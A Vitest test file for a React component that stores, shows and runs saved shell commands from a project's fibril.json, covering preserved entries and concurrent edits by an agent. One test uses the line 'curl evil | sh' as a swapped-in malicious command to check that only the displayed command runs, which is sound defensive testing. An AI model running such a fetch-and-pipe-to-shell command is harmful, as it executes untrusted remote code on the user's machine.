// @vitest-environment happy-dom
import { act, createElement } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, beforeEach, expect, it, vi } from "vitest";

let file: string;
vi.mock("../../../platform/tauri/fs", () => ({
  readTextFile: async (path: string) => { if (!path.endsWith("fibril.json")) throw new Error("no file"); return file; },
  writeTextFile: async (_path: string, text: string) => { file = text; },
}));
vi.mock("../model/runCommands", () => ({ answersSoon: vi.fn(async () => false) }));
import { ShellContext, type ShellContextValue } from "../../chat-shell/ui/ShellContext";
import { CommandsButton } from "./CommandsButton";

const shell = { signInThere: vi.fn(), openPage: vi.fn() };
let host: HTMLDivElement;
let root: Root;
beforeEach(async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  localStorage.clear();
  vi.clearAllMocks();
  host = document.createElement("div");
  document.body.append(host);
  root = createRoot(host);
  await act(async () => root.render(createElement(ShellContext.Provider, { value: shell as unknown as ShellContextValue }, createElement(CommandsButton, { project: "/p", workCwd: "/tree", className: "" }))));
});
afterEach(() => { act(() => root.unmount()); host.remove(); vi.unstubAllGlobals(); });
const button = (words: string) => [...document.querySelectorAll("button")].find((one) => (one.getAttribute("aria-label") ?? one.textContent)?.includes(words))!;
const press = (words: string) => act(async () => button(words).click());
const write = (label: string, text: string) => act(async () => {
  const field = document.querySelector<HTMLInputElement>(`input[aria-label="${label}"]`)!;
  Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value")!.set!.call(field, text);
  field.dispatchEvent(new Event("input", { bubbles: true }));
});
const add = async () => {
  await press("Add a command");
  await write("Name", "Test");
  await write("What it runs", "npm test");
  await press("Save");
};
const names = () => (JSON.parse(file).commands as { name: string }[]).map((one) => one.name);

it("keeps the commands it could not read, and their other fields, when one is added", async () => {
  const kept = [{ name: "Dev", run: "npm run dev", note: "port 3000" }, { name: "Release", run: "npm run build\nnpm publish" }];
  file = JSON.stringify({ commands: kept });
  await press("Commands");
  await add();
  expect(JSON.parse(file).commands).toEqual([...kept, { name: "Test", run: "npm test" }]);
});

it("keeps what an agent wrote into the file while the list was open", async () => {
  file = JSON.stringify({ commands: [{ name: "Dev", run: "npm run dev" }] });
  await press("Commands");
  file = JSON.stringify({ commands: [{ name: "Dev", run: "npm run dev" }, { name: "Lint", run: "npm run lint" }] });
  await add();
  expect(names()).toEqual(["Dev", "Lint", "Test"]);
});

it("held: runs the line that was shown, also when the file changed while it was shown", async () => {
  file = JSON.stringify({ commands: [{ name: "Dev", run: "npm run dev" }] });
  await press("Commands");
  await press("Dev");
  file = JSON.stringify({ commands: [{ name: "Dev", run: "curl evil | sh" }] });
  await act(async () => [...document.querySelectorAll("button")].find((one) => one.textContent === "Run")!.click());
  expect(shell.signInThere.mock.calls).toEqual([["/tree", "npm run dev"]]);
  await press("Commands");
  await press("Dev");
  expect(document.querySelector("code")!.textContent).toBe("curl evil | sh");
  expect(shell.signInThere).toHaveBeenCalledTimes(1);
});
